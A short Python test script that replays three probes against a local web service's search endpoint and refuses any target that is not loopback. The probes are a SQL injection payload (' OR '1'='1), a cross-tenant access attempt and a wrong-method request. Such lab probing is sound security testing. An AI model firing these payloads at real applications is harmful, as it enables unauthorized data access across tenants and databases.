#!/usr/bin/env python3
"""Bounded local attack replay; sends at most three synthetic HTTP requests."""
import argparse
from urllib.error import HTTPError, URLError
from urllib.parse import urlencode
from urllib.request import Request, urlopen

PAYLOAD = "' OR '1'='1"
def main():
    p=argparse.ArgumentParser(); p.add_argument('--base',default='http://127.0.0.1:32691'); p.add_argument('--kind',choices=('sqli','tenant','method'),default='sqli'); a=p.parse_args()
    if not a.base.startswith(('http://127.0.0.1:','http://localhost:')): raise SystemExit('refusing non-loopback target')
    if a.kind=='sqli': url=a.base+'/api/search?'+urlencode({'q':PAYLOAD,'tenant':'acme'}); method='GET'; body=None
    elif a.kind=='tenant': url=a.base+'/api/search?'+urlencode({'q':'catalog','tenant':'other'}); method='GET'; body=None
    else: url=a.base+'/api/search?'+urlencode({'q':'catalog','tenant':'acme'}); method='POST'; body=b'{}'
    req=Request(url,data=body,headers={'Content-Type':'application/json'},method=method)
    try:
        with urlopen(req,timeout=3) as r: print(f'HTTP {r.status} {r.read().decode(errors="replace")}')
    except HTTPError as e: print(f'HTTP {e.code} {e.read().decode(errors="replace")}')
    except (URLError,TimeoutError,OSError) as e: raise SystemExit(f'local lab request failed: {e}')
if __name__=='__main__': main()
